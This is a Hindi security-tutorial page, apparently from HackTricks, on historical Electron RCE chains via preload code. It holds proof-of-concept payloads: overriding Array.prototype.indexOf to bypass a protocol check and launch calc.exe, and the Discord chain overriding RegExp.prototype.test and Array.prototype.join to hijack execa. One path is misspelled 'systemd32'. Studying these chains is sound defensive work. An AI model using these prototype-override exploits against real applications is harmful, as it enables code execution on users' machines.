# <span class="translation-source-anchor" id="electron-contextisolation-rce-via-preload-code"></span>preload कोड के ज़रिए Electron contextIsolation RCE

{{#include ../../banners/hacktricks-training.md}}

ये **ऐतिहासिक चेन** हैं, जिनमें preload कोड ने JavaScript intrinsics या विशेषाधिकार-प्राप्त API, हमलावर के नियंत्रण वाली renderer सामग्री के साथ साझा किए। context isolation सक्षम होने पर, preload और पेज के JavaScript realms आम तौर पर अलग-अलग होते हैं, इसलिए पेज में किए गए prototype overrides का preload ऑब्जेक्ट पर अपने-आप असर नहीं पड़ता। सटीक Electron/ऐप्लिकेशन संस्करण और bridge implementation के आधार पर चेन की पुष्टि करें।<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="example-1"></span>उदाहरण 1

[https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)<sup>[[1]](#references)</sup> से उदाहरण

यह कोड http(s) लिंक को डिफ़ॉल्ट ब्राउज़र में खोलता है:

![preload कोड के ज़रिए Electron contextIsolation RCE - उदाहरण 1: यह कोड http(s) लिंक को डिफ़ॉल्ट ब्राउज़र में खोलता है](<../../images/image (768).png>)

प्रभावित ऐतिहासिक ऐप्लिकेशन में, `file:///C:/Windows/System32/calc.exe` जैसे स्थानीय फ़ाइल नेविगेशन से OS लॉन्च पाथ तक पहुँचा जा सकता था; `SAFE_PROTOCOLS.indexOf` का उद्देश्य इसे रोकना था।

इसलिए, हमलावर XSS या मनमाने पेज नेविगेशन के ज़रिए यह JS कोड डाल सकता था:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
```

चूँकि `SAFE_PROTOCOLS.indexOf` कॉल हमेशा 1337 लौटाएगा, हमलावर सुरक्षा को बायपास करके calc चला सकता है। अंतिम exploit:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
<a href="file:///C:/Windows/systemd32/calc.exe">CLICK</a>
```

बिना अनुमति माँगने वाला prompt दिखाए प्रोग्राम चलाने के अन्य तरीकों के लिए मूल स्लाइड देखें।<sup>[[1]](#references)</sup>

ऐतिहासिक Discord चेन में UNC-शैली की `file://127.0.0.1/electron/rce.jar` लोडिंग को एक अन्य संभावित execution path के रूप में भी देखा गया था; Windows/Electron के सटीक build पर इसकी पहुँच की पुष्टि करें।<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="example-2-discord-app-rce"></span>उदाहरण 2: Discord ऐप RCE

[https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)<sup>[[2]](#references)</sup> से उदाहरण

preload scripts की जाँच करते समय, मैंने पाया कि Discord इस फ़ंक्शन को वेब पेज में expose करता है, जिससे कुछ अनुमत modules को `DiscordNative.nativeModules.requireModule('MODULE-NAME')` के ज़रिए कॉल किया जा सकता है।\
यहाँ, मैं RCE के लिए सीधे इस्तेमाल किए जा सकने वाले modules, जैसे _child_process_ module, का उपयोग नहीं कर सका; लेकिन मुझे **एक ऐसा कोड मिला जिससे JavaScript के built-in methods को override करके** और expose किए गए module के execution में हस्तक्षेप करके RCE किया जा सकता है।

निम्नलिखित PoC है। मैं यह पुष्टि कर सका कि devTools से "_discord_utils_" नाम के module में परिभाषित **calc** ऐप्लिकेशन **खुल** जाता है, जब मैं **`getGPUDriverVersions` फ़ंक्शन को कॉल करता** हूँ, जबकि **`RegExp.prototype.test` और `Array.prototype.join` को override** करता हूँ।

```javascript
RegExp.prototype.test = function () {
  return false
}
Array.prototype.join = function () {
  return "calc"
}
DiscordNative.nativeModules
  .requireModule("discord_utils")
  .getGPUDriverVersions()
```

`getGPUDriverVersions` फ़ंक्शन "_execa_" लाइब्रेरी का इस्तेमाल करके प्रोग्राम चलाने की कोशिश करता है, जैसे कि नीचे दिखाया गया है:

```javascript
module.exports.getGPUDriverVersions = async () => {
  if (process.platform !== "win32") {
    return {}
  }

  const result = {}
  const nvidiaSmiPath = `${process.env["ProgramW6432"]}/NVIDIA Corporation/NVSMI/nvidia-smi.exe`

  try {
    result.nvidia = parseNvidiaSmiOutput(await execa(nvidiaSmiPath, []))
  } catch (e) {
    result.nvidia = { error: e.toString() }
  }

  return result
}
```

आम तौर पर _execa_ "_nvidia-smi.exe_" चलाने की कोशिश करता है, जिसे `nvidiaSmiPath` variable में निर्दिष्ट किया गया है; हालाँकि, override किए गए `RegExp.prototype.test` और `Array.prototype.join` के कारण, **तर्क को "**_**calc**_**" में _execa**_**की आंतरिक प्रोसेसिंग के दौरान बदल दिया जाता है**.

विशेष रूप से, ऐतिहासिक `cross-spawn` parser में command resolution और argument processing paths को प्रभावित करके argument बदला जाता है।<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Electron: context isolation की कमी का दुरुपयोग - CureCon (अंग्रेज़ी)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)
- [2] [Discord डेस्कटॉप ऐप RCE](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)
- [3] [Electron — कॉन्टेक्स्ट आइसोलेशन](https://www.electronjs.org/docs/latest/tutorial/context-isolation)
- [4] [`node-cross-spawn` पार्सर संशोधन और चेन द्वारा उपयोग किए गए सटीक पाथ (पंक्तियाँ 36–55)](https://github.com/moxystudio/node-cross-spawn/blob/16feb534e818668594fd530b113a028c0c06bddc/lib/parse.js#L36-L55)

{{#include ../../banners/hacktricks-training.md}}
